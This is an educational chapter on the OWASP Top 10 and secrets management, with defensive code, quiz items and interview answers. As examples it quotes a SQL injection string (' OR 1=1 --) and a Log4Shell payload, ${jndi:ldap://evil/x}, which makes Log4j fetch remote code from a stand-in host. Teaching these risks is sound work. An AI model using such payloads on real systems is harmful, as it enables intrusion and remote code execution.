title: The OWASP Top 10 and Keeping Secrets

The OWASP Top 10 is the industry's shared list of the most common and most damaging web application risks. This chapter walks the list with an example of each, goes deep on the four that cause the most real breaches, and ends with how to keep passwords, keys and tokens out of attackers' hands.

## Cheat sheet

| Term | What it means |
| --- | --- |
| OWASP | The Open Worldwide Application Security Project, a non-profit that publishes free security guides |
| OWASP Top 10 | A ranked list of web risk categories, built from data on real applications; editions in 2017, 2021 and 2025 |
| Broken access control | A user can do or see something they should not: the most common risk on the list |
| IDOR | Insecure direct object reference: changing an id in a request gets someone else's data |
| Function-level access control | Checking the user's role for each action or route, not just whether they are logged in |
| Mass assignment | The server copies every field the client sends, including ones like `role` |
| Security misconfiguration | Insecure settings: defaults, debug mode, open storage, missing headers |
| Supply chain attack | Getting malicious code into your app through a dependency, build tool or update |
| Lockfile | `package-lock.json`: the exact version and hash of every installed package |
| SBOM | Software bill of materials: a list of every component inside your software |
| Secret | Anything that grants access: passwords, API keys, tokens, private keys |
| Secret manager | A service that stores secrets encrypted and hands them to apps at run time (Vault, AWS Secrets Manager) |
| Rotation | Replacing a secret with a new one and revoking the old one |

> remember Words first: **authentication** asks "who are you?" and **authorization** asks "what may you do?". **Access control** is authorization enforced on every request. A **dependency** is someone else's package your code uses; a **transitive** dependency is one that your dependencies pull in. A **CVE** is the public id of a known vulnerability, like CVE-2021-44228.

## The list, one example each

The **2021** edition is the one most interviews and courses still quote. Each category is a family of weaknesses, not a single bug:

| # | Category | One-line example |
| --- | --- | --- |
| A01 | Broken Access Control | Changing `/orders/123` to `/orders/124` shows someone else's order |
| A02 | Cryptographic Failures | Passwords stored with unsalted MD5; card data sent over plain HTTP |
| A03 | Injection | `' OR 1=1 --` in a login form; XSS is counted here too |
| A04 | Insecure Design | A reset flow that trusts security questions anyone can look up |
| A05 | Security Misconfiguration | Debug mode on in production, a public storage bucket, default passwords; XXE is counted here |
| A06 | Vulnerable and Outdated Components | An old Log4j that lets one log line run code (Log4Shell) |
| A07 | Identification and Authentication Failures | No limit on login attempts; session ids that never expire |
| A08 | Software and Data Integrity Failures | Unsigned updates; deserialising untrusted data; a CI pipeline anyone can change |
| A09 | Security Logging and Monitoring Failures | A breach goes unnoticed for months because nothing was logged or watched |
| A10 | Server-Side Request Forgery | A "fetch this URL" feature reads the cloud metadata service |

A paragraph on each:

- **A01 Broken Access Control.** The server forgets to check that **this** user may touch **this** thing: IDOR, admin routes open to everyone, editing another user's profile by changing a hidden field. Deep dive below.
- **A02 Cryptographic Failures.** Sensitive data unprotected or protected badly: no HTTPS, old TLS, fast or unsalted password hashes, hard-coded keys, home-made encryption. See [Hashing and encryption](#s08).
- **A03 Injection.** Untrusted input is mixed into a command or query and changes its meaning: SQL, NoSQL, OS commands, LDAP, and HTML or JavaScript (XSS). The fix is to keep data and code apart: parameterised queries, safe APIs, output encoding.
- **A04 Insecure Design.** The flaw is in the plan, not the code: a coupon that can be used unlimited times, a transfer flow with no limit, password recovery by "mother's maiden name". Perfect code cannot fix a bad design. Threat modelling during design is the defence.
- **A05 Security Misconfiguration.** Everything was built right but set up wrong. Deep dive below.
- **A06 Vulnerable and Outdated Components.** You run a library, framework or server with a known hole. Equifax (2017) was breached through an Apache Struts bug that had a patch for two months. Deep dive below.
- **A07 Identification and Authentication Failures.** Weak login: no rate limits (see [Abuse](#s09)), weak password rules, missing MFA, session ids in URLs, sessions that survive logout. See the Authentication part.
- **A08 Software and Data Integrity Failures.** Trusting code or data without checking it: auto-updates without signatures, CDN scripts without integrity hashes, insecure deserialisation (see [Server attacks](#s07)), and build pipelines that attackers can change, as in the SolarWinds attack (2020).
- **A09 Security Logging and Monitoring Failures.** Attacks that nobody sees cannot be stopped. Deep dive below.
- **A10 SSRF.** Your server fetches a URL the attacker chose, reaching internal services. See [Server attacks](#s07).

### A user notices that changing `/api/invoices/5001` to `/api/invoices/5002` shows another company's invoice. Which OWASP category is this?
level: easy
options: Injection | Broken Access Control | Cryptographic Failures | Security Misconfiguration
answer: b
sim: s10-idor req=orders/124 check=logged-in
1. Nothing was injected and nothing was decrypted: the request is perfectly normal.
2. The server simply returned an object without checking that the logged-in user owns it.
3. That is an IDOR, the classic case of broken access control (A01).

### A shop lets each customer apply a 50% welcome coupon, but nothing stops the same coupon being applied again to the same order. The code does exactly what was specified. Which category fits best?
level: medium
options: Injection | Vulnerable Components | Security Misconfiguration | Insecure Design
answer: d
1. There is no bug in the code: it does what the specification says.
2. The flaw is in the business rules: nobody decided that a coupon is single-use.
3. Missing or wrong rules like this are insecure design (A04). They are found by threat modelling and abuse cases at design time, not by scanners.

## Broken access control in depth

Broken access control has been number one since 2021, found in some form in most applications tested. It comes in a few shapes.

**IDOR** (insecure direct object reference). The URL or body names an object by id, and the server fetches it without asking whose it is. You are logged in as ana; try changing the request:

```sim s10-idor
req=orders/124
check=logged-in
```

The fix is to put the ownership check **in the query itself**, so it can never be forgotten in one route:

```js orders.js
app.get("/api/orders/:id", requireLogin, async (req, res) => {
  const { rows } = await db.query(
    "SELECT id, total, status FROM orders WHERE id = $1 AND user_id = $2",
    [req.params.id, req.user.id]          // whose order, from the session, never from the request
  );
  if (!rows.length) return res.status(404).json({ error: "not found" });
  res.json(rows[0]);
});
```

**Missing function-level checks.** The admin page's link is hidden from normal users, but `GET /api/admin/users` only checks that someone is logged in. Hiding a button is not security; every route checks the role:

```js
const requireRole = (role) => (req, res, next) =>
  req.user?.roles.includes(role) ? next() : res.status(403).json({ error: "forbidden" });

app.get("/api/admin/users", requireLogin, requireRole("admin"), listUsers);
```

**Mass assignment.** `PATCH /api/me` with `{"name": "Ana", "role": "admin"}`, and the server runs `user.update(req.body)`. Copy only the fields a user may change: `const { name, avatar } = req.body`.

**Others:** trusting a role or user id sent by the client (in a hidden field, a header, or an unverified JWT claim); `GET` checked but `PUT` and `DELETE` on the same URL not; CORS that reflects any origin with credentials; directory listings and predictable file URLs.

> trap UUIDs are not access control: random ids instead of 1, 2, 3 make ids harder to guess, but that is all. Ids leak through URLs, logs, emails and shared links. The server must still check ownership on every request.

> tip Deny by default and check in one place: a middleware or policy layer (see [Authorization](#u12)) that every route goes through, plus automated tests that call each endpoint as the wrong user and expect `403` or `404`.

### What is the right fix for an IDOR on `/api/orders/:id`?
level: medium
options: Switch ids to UUIDs so they cannot be guessed | Hide the order ids in the user interface | Look the order up with both its id and the logged-in user's id, and return 404 if there is no match | Check the `Referer` header
answer: c
sim: s10-idor req=orders/124 check=owner+role
1. UUIDs only make ids harder to guess; leaked ids still work.
2. Hiding ids in the UI does nothing: attackers send requests directly.
3. The `Referer` header is set by the client and can be anything.
4. Filtering by owner in the query means another user's order is simply not found.

### For someone else's order, should the API answer 403 Forbidden or 404 Not Found?
level: medium
options: 404 is usually better: it does not reveal that the order exists | 403 is required by HTTP | 200 with an empty body | 500, since it is an error
answer: a
1. A 403 says "this exists, but not for you", which confirms valid ids to someone probing.
2. A 404 treats other people's objects as if they do not exist, revealing nothing.
3. Both deny access, which is the part that matters; many APIs use 404 for objects and 403 for whole routes the user's role may not use.

### A normal user sends `PATCH /api/me` with `{"name":"Ana","isAdmin":true}` and becomes an admin. What went wrong?
level: medium
options: SQL injection | A weak password | A missing CSRF token | Mass assignment: the server saved every field in the body instead of only the ones a user may change
answer: d
1. The request is well-formed JSON; nothing was injected.
2. The server passed the whole body to the update, so `isAdmin` was saved too.
3. Fix: an allow list of editable fields (or a schema that rejects unknown ones), and keep role changes on a separate admin-only route.

## Security misconfiguration

The code can be perfect and the deployment still wide open. Common cases:

- **Defaults left on**: default admin passwords, sample apps, the database listening on all interfaces.
- **Debug output**: stack traces and framework debug pages in production showing code, paths, versions, sometimes environment variables.
- **Open cloud storage**: S3 buckets or blob containers readable by anyone; database or Elasticsearch ports open to the internet.
- **Missing headers**: no `Content-Security-Policy`, `Strict-Transport-Security`, `X-Content-Type-Options`.
- **Too-open CORS**, directory listing, verbose `Server` and `X-Powered-By` headers.
- **Unpatched or unhardened** servers, containers running as root, unused ports open.

Score a server: tap each item that is already fixed.

```sim s10-config
fixed=4,8
```

The defences are about **repeatability**: build every environment from code (Terraform, Docker, Helm), with secure defaults, so production does not depend on someone remembering a checklist. Then scan for drift: cloud security posture tools, container scanners, and header checks in CI.

```js app.js
import helmet from "helmet";
app.disable("x-powered-by");
app.use(helmet());                                   // sensible security headers
app.use((err, req, res, next) => {                   // never send stack traces to clients
  console.error(err);
  res.status(500).json({ error: "something went wrong", id: req.id });
});
```

### A production error page shows a full stack trace with file paths and library versions. Why does that matter?
level: easy
options: It slows the page down | It tells attackers exactly which code and versions to target, and sometimes leaks secrets | It breaks the page layout | It does not matter if the site uses HTTPS
answer: b
sim: s10-config fixed=1,2,3
1. A stack trace reveals the framework, library versions and file layout, which point straight at known vulnerabilities.
2. Debug pages can also print configuration and environment variables, which often include secrets.
3. Log the details on the server with a request id, and show the user a plain message with that id.

## Vulnerable components and the supply chain

A typical Node app has a few dozen direct dependencies and hundreds or thousands of transitive ones. Each is code you run with your app's full rights, written by people you have never met. Two different risks:

1. **Known vulnerabilities** in versions you use, like **Log4Shell** (CVE-2021-44228, December 2021): a log message containing `${jndi:ldap://evil/x}` made Java's Log4j load and run remote code, and Log4j was inside a huge number of products.
2. **Malicious packages**: typosquats (`expresss`, `crossenv`), hijacked maintainer accounts publishing poisoned versions (popular npm packages such as `chalk` and `debug` in 2025, followed by the self-spreading "Shai-Hulud" worm), and long-planned backdoors like the one found in **xz utils** in 2024.

The defences:

| Practice | Why |
| --- | --- |
| Commit the **lockfile**, and install with `npm ci` in CI and production | Everyone gets the exact same versions and hashes; a new poisoned version is not picked up silently |
| `npm audit` (or Snyk, OSV-Scanner) in CI | Fails the build on known vulnerabilities |
| **Dependabot** or **Renovate** | Opens update pull requests, so patching is routine, not a project |
| Fewer dependencies | Every package is attack surface; do you need one for left-padding a string? |
| `--ignore-scripts` or an allow list for install scripts | Many malicious packages run their payload in a `postinstall` script |
| Wait a few days before adopting brand new versions | Most poisoned releases are caught and pulled within hours or days |
| Check provenance and signatures, publish with 2FA | `npm audit signatures`; trusted publishing from CI |
| An **SBOM** for what you ship | When the next Log4Shell lands, you know in minutes whether you are affected |
| Subresource Integrity for CDN scripts | `<script src=... integrity="sha384-...">` refuses a changed file |

```bash
npm ci                    # exactly what package-lock.json says, or fail
npm audit --omit=dev      # known vulnerabilities in what ships
npm audit fix             # upgrade within the allowed ranges
npm audit signatures      # verify registry signatures and provenance
npm ls lodash             # who pulls in this package, and which version
```

### Why should CI and production install with `npm ci` rather than `npm install`?
level: medium
options: `npm ci` is the only command that runs tests | `npm install` cannot install from a lockfile | `npm ci` installs exactly the versions and hashes in `package-lock.json`, and fails if it does not match `package.json` | `npm ci` skips all dependencies
answer: c
1. `npm install` may resolve version ranges to newer releases and rewrite the lockfile.
2. `npm ci` deletes `node_modules` and installs exactly what the lockfile pins, checking each package's integrity hash.
3. Builds become repeatable, and a newly published (possibly poisoned) version cannot sneak in without a reviewed lockfile change.

### A developer installs `reqeusts` instead of `requests`, and their machine starts sending SSH keys to an unknown server. What kind of attack is this?
level: hard
options: Typosquatting: a malicious package named like a popular one, with a payload in its install script | SQL injection | A known CVE in `requests` | A misconfigured firewall
answer: a
1. Attackers publish packages whose names are common misspellings of popular ones.
2. The payload usually runs at install time (a `postinstall` script, or `setup.py`), before any code imports it.
3. Defences: check names before installing, lockfiles and review of new dependencies, install scripts off by default, and registry tools that flag new, look-alike packages.

## Logging and monitoring

Breaches are often found months later, and often by someone outside the company. Logging and monitoring shorten that.

**Log** security-relevant events, with who, what, when, from where, and the outcome:

- logins (success and failure), logouts, MFA changes, password resets;
- access-control failures (`403`s), input validation failures;
- admin actions, permission and role changes, data exports;
- changes to security settings, API keys created or revoked.

**Never log** passwords, session ids, access tokens, API keys, full card numbers or other secrets; mask personal data where you can. A log full of tokens is itself a breach.

**Monitor and alert**: ship logs to a central place the app cannot edit (so an attacker cannot erase their tracks), keep them long enough to investigate (months, not days), and alert on patterns: a spike in failed logins, many `403`s from one user, an admin login from a new country, a sudden large export. An alert that nobody reads is not monitoring; route it to someone on call with a runbook.

```json one good log line
{"ts":"2026-03-04T10:15:22Z","event":"login_failed","user":"u_8f2c","ip":"203.0.113.9","reason":"bad_password","req":"r_51ab"}
```

### Which of these should never appear in your logs?
level: easy
options: The user id and IP of a failed login | Bearer tokens and session cookies from request headers | The time of an admin action | The request id of an error
answer: b
1. User ids, IPs, times and request ids are exactly what an investigation needs.
2. A bearer token or session cookie lets anyone who reads the log act as that user.
3. Logs are copied to many systems and read by many people, so redact credentials before they are written.

### Which alert would best catch a credential stuffing attack in progress?
level: medium
options: CPU above 90% | A spike in failed logins across many different accounts, with many unknown usernames | One user changing their password | A new deploy finishing
answer: b
1. Stuffing tries many accounts once each, using leaked pairs, many of which do not exist on your site.
2. So the signal is site-wide: the failure rate and the share of unknown usernames jump, often from data-centre IPs.
3. CPU is a weak signal (many things cause it), and the other two are normal events.

## What changed in 2025

OWASP published a new edition in late 2025, built from more data. The main changes from 2021:

| 2025 | Change from 2021 |
| --- | --- |
| A01 Broken Access Control | Still first; SSRF is now counted inside it |
| A02 Security Misconfiguration | Up from fifth |
| A03 Software Supply Chain Failures | New name and wider scope for vulnerable components: also build systems, registries and malicious packages |
| A04 Cryptographic Failures | Down from second |
| A05 Injection | Down from third |
| A06 Insecure Design | Down from fourth |
| A07 Authentication Failures | Renamed |
| A08 Software or Data Integrity Failures | Same idea |
| A09 Security Logging and Alerting Failures | Now stresses alerting, not just logging |
| A10 Mishandling of Exceptional Conditions | New: errors that fail open, leak details, or leave things half done |

"Fail open" means that when something goes wrong, the code allows the action instead of refusing it: for example a permission check that throws an error and is caught by code that carries on. Secure code **fails closed**.

## Keeping secrets

Secrets (database passwords, API keys, signing keys, OAuth client secrets) leak in boring ways: committed to git, pasted into chat, printed in logs, baked into a Docker image, or left in a front-end bundle where anyone can read them.

**Rule 1: secrets never go in code.** Not in source, not in config files committed to git, not in the front end. Anything sent to the browser is public.

**Environment variables** are the classic next step, and fine for small apps. In development they come from a `.env` file that is listed in `.gitignore`; commit a `.env.example` with names and fake values instead.

```bash .gitignore
.env
.env.*
!.env.example
```

Their limits: they are visible to anything running as that user, they get printed by debug pages and crash reports, they are copied into child processes, and nobody knows who read them.

**Secret managers** (AWS Secrets Manager, GCP Secret Manager, Azure Key Vault, HashiCorp Vault, Doppler, 1Password) are the next level: secrets are encrypted, access is controlled per service and logged, and they can be **rotated** automatically. The app fetches them at start-up, or the platform injects them.

**Better still, no long-lived secret at all.** Cloud roles give a server short-lived credentials automatically; CI systems like GitHub Actions can use **OIDC** to get a cloud token that lasts minutes instead of storing a cloud key; databases can accept IAM tokens.

**Scan** so mistakes are caught: GitHub secret scanning and push protection, and tools like gitleaks or TruffleHog in a pre-commit hook and in CI.

```bash
trufflehog git file://. --only-verified    # search the whole history for live secrets
```

> trap Deleting the file in a new commit does not remove a secret: it is still in the git history, in every clone and fork, and bots scan public GitHub for keys within minutes of a push. Treat any committed secret as **leaked**, and rotate it.

When a secret leaks, put these steps in order:

```sim arrange
items=Create a new key at the provider|Deploy the new key from the secret manager|Revoke the leaked key|Check the provider's logs for use of the leaked key|Add secret scanning so it cannot happen again
lines=yes
```

For each step, ask what breaks if you do it too early, and what the attacker can still do while you wait. The usual order keeps the app running and shuts the attacker out within minutes; but if the key is being abused right now, revoke it first and accept a short outage.

### A developer commits `.env` with the production database password, notices, and deletes the file in the next commit a minute later. Is the password safe?
level: easy
options: Yes, it was only public for a minute | Yes, deleting the file removes it from git | No: it is still in the history and may already be copied; rotate it now | No, but only forks can see it
answer: c
1. Git keeps every version of every file; the old commit still contains `.env`.
2. Automated scanners watch public pushes and can copy keys within minutes.
3. The only safe assumption is that it leaked: change the password, check access logs, then clean the history and add scanning.

### Where should a production app's database password live?
level: easy
options: In a secret manager, injected into the app at run time | In the source code, so it is versioned | In the front-end bundle | In the README
answer: a
1. Source code and READMEs are copied, shared and often public.
2. Anything in a front-end bundle is downloaded by every visitor.
3. A secret manager keeps it encrypted, limits who and what can read it, logs access and supports rotation.

## Interview questions

### What is the OWASP Top 10? Name the categories you know and give an example of a few. *
level: easy
The **OWASP Top 10** is a regularly updated awareness list of the most critical web application security risks, built from data on hundreds of thousands of applications plus a community survey. It is a starting point for training and reviews, not a complete standard (OWASP ASVS is the detailed checklist).

The 2021 list: **A01** Broken Access Control, **A02** Cryptographic Failures, **A03** Injection (including XSS), **A04** Insecure Design, **A05** Security Misconfiguration, **A06** Vulnerable and Outdated Components, **A07** Identification and Authentication Failures, **A08** Software and Data Integrity Failures, **A09** Security Logging and Monitoring Failures, **A10** SSRF.

Examples to give: an IDOR for A01, SQL injection and its parameterised-query fix for A03, Log4Shell for A06, credential stuffing for A07. Mention the **2025** edition: broken access control still first (with SSRF folded in), misconfiguration up to second, a new **Software Supply Chain Failures** category, and a new **Mishandling of Exceptional Conditions** category.

### What is an IDOR, and how do you prevent it? *
level: medium
An **IDOR** (insecure direct object reference) is when an endpoint takes an object id from the request (`/api/orders/124`, `?invoice=5002`, a field in a JSON body) and acts on that object without checking that the current user is allowed to. Changing the id gives access to other users' data, or lets you edit or delete it.

Prevention:

- **Scope every query by the user** from the session: `WHERE id = $1 AND user_id = $2`, or load the object and check a policy (`can(user, "read", order)`).
- Apply it to **every method**: `GET`, `PUT`, `PATCH`, `DELETE`, and nested routes (`/orders/124/items`).
- **Centralise** authorization in middleware or a policy library, deny by default.
- **Test** it: automated tests that call each endpoint as another user and expect `403` or `404`.
- Prefer `404` for objects the user may not see, so ids cannot be probed.

Random UUIDs reduce guessing but are **not** a fix: ids leak in URLs, logs and shared links.

### Besides IDOR, what other forms of broken access control should you look for?
level: medium
- **Missing function-level checks**: admin or internal routes that only check "logged in", or rely on the UI hiding them.
- **Privilege escalation through input**: mass assignment (`role`, `isAdmin` in a body), trusting a `userId` or role from a header, hidden field or unverified token claim.
- **Method gaps**: `GET` checked but `DELETE` on the same path is not.
- **Multi-tenant leaks**: queries that filter by user but not by organisation, or caches keyed without the tenant.
- **CORS** that reflects any origin with `Access-Control-Allow-Credentials: true`.
- **Forced browsing**: unlinked but reachable pages and files (`/backup.zip`, `/admin`).
- **JWT trust bugs**: accepting `alg: none` or not verifying the signature before reading claims.
- **SSRF**, which the 2025 list counts here: the server is tricked into accessing what the user cannot.

The cure is the same everywhere: decide in one place, on the server, from trusted identity, deny by default, and test as the wrong user.

### What counts as security misconfiguration, and how do you prevent it at scale?
level: medium
Insecure settings rather than insecure code: default credentials, debug mode and stack traces in production, public cloud storage, databases or admin panels open to the internet, directory listing, missing security headers, permissive CORS, verbose version headers, unpatched servers, containers running as root, unnecessary features and ports.

At scale, prevention is about not relying on people remembering:

1. **Infrastructure as code** (Terraform, Kubernetes manifests) with reviewed, secure defaults, so every environment is built the same way.
2. **Policy checks in CI** (tfsec, Checkov, OPA) that fail a build which opens a bucket or a port.
3. **Hardened base images**, minimal containers, non-root users.
4. **Continuous scanning** for drift: cloud security posture management, external attack surface scans, header and TLS checks.
5. Separate settings per environment, with production locked down and debug off by construction.

### How do you manage the risk from third-party dependencies? *
level: medium
Two problems: **known vulnerabilities** and **malicious code**.

For known vulnerabilities:

- an inventory (**SBOM**) and a lockfile, so you know exactly what you run;
- **scanning** in CI (`npm audit`, Snyk, OSV-Scanner, GitHub Dependabot alerts) and failing on serious, reachable issues;
- **automated updates** (Dependabot, Renovate) with good tests, so upgrades are small and frequent;
- a process to patch critical CVEs in days, like Log4Shell.

For the supply chain:

- `npm ci` with a committed lockfile and integrity hashes; review lockfile changes;
- vet new packages (popularity, maintainers, age, install scripts); watch for typosquats;
- disable or allow list **install scripts**; build in isolated CI runners with no long-lived secrets;
- consider a short delay before adopting brand new releases; use a private registry proxy;
- verify **provenance** and signatures; protect your own publishing with 2FA and trusted publishing;
- fewer dependencies overall.

Examples worth naming: event-stream (2018), Log4Shell (2021), the xz utils backdoor (2024), and the 2025 npm account takeovers and worm.

### What should an application log for security, and what should it never log?
level: medium
Log events that help **detect** and **investigate**:

- authentication: logins, failures, MFA and password changes, lockouts;
- authorization failures (`403`s), validation failures that look like probing;
- privileged actions: role changes, admin operations, exports, key creation and deletion;
- each with time (UTC), user id, IP, user agent, request id, outcome.

Never log: passwords (even wrong ones, which are often a typo of the right one), session ids, access and refresh tokens, API keys, full card numbers, private keys, and minimise personal data (mask emails or phone numbers where possible).

Around the logs: central, append-only storage the app cannot alter; time sync; retention long enough for investigations; **alerts** on patterns with an owner and a runbook; and protection against **log injection** (escape newlines, use structured JSON logs). The 2025 OWASP list renamed the category to stress **alerting**: logs nobody looks at do not stop attacks.

### How do you manage secrets in an application? *
level: medium
A ladder, from worst to best:

1. **In code or committed config**: never. Not in front-end code either; the browser makes it public.
2. **Environment variables** from an uncommitted `.env` locally and the platform's settings in production: acceptable for small apps, but visible to the process and its children, often leaked by debug output, with no audit or rotation.
3. **A secret manager** (Vault, AWS or GCP Secret Manager, Azure Key Vault): encrypted, access controlled per service, every read logged, rotation supported, injected at run time.
4. **No static secrets**: cloud workload identities and IAM roles, OIDC federation from CI, short-lived database credentials issued on demand.

Supporting practices:

- **Least privilege**: each service gets its own credentials with only the rights it needs.
- **Rotation** on a schedule and immediately on any suspicion; design apps to reload secrets without a redeploy.
- **Scanning** (push protection, gitleaks, TruffleHog) in pre-commit hooks and CI.
- **Separate** secrets per environment; developers do not need production secrets.
- Keep secrets out of logs, error messages, Docker image layers and build arguments.

### A secret has been pushed to a public GitHub repository. Walk me through your response.
level: hard
Assume it is **already compromised**: bots scan public pushes within minutes.

1. **Contain**: create a replacement credential, deploy it (via the secret manager), and **revoke** the leaked one. If it is being abused right now, revoke first and accept downtime.
2. **Investigate**: check the provider's audit logs (cloud CloudTrail, database logs, API usage) for any use of the leaked secret from the moment it was pushed. Look for new users, keys, instances or data exports created by the attacker, and remove them.
3. **Assess impact**: what could the key reach? If data was accessed, follow your incident and disclosure process (legal duties may apply).
4. **Clean up**: remove it from the code, and from history with `git filter-repo` if needed, but knowing that clones and forks remain, which is why rotation comes first.
5. **Prevent**: enable push protection and secret scanning, add a pre-commit scanner, move the secret to a secret manager or replace it with short-lived credentials, and hold a blameless review of how it happened.

The key point interviewers listen for: **rotating** the secret, not just deleting the commit.

### What is the difference between an insecure design and an implementation bug?
level: hard
- An **implementation bug** is code that does not do what was intended: a missing ownership check, string-built SQL, an unescaped output. The design was fine; fixing the code fixes it.
- An **insecure design** is a plan that is unsafe even if coded perfectly: security questions for account recovery, a "forgot password" link that never expires, a money transfer with no limits or confirmation, a multi-tenant system where tenants share one database user, trusting the client to compute a price.

Why OWASP separates them (A04): you cannot scan or patch your way out of a bad design; it has to be caught earlier. The tools are **threat modelling** (asking "what could go wrong?" for each feature, for example with STRIDE), **abuse cases** next to use cases, secure design patterns and reference architectures, limits on business actions, and security review before building. A good interview answer gives one example of each and says that design flaws are usually far more expensive to fix late.
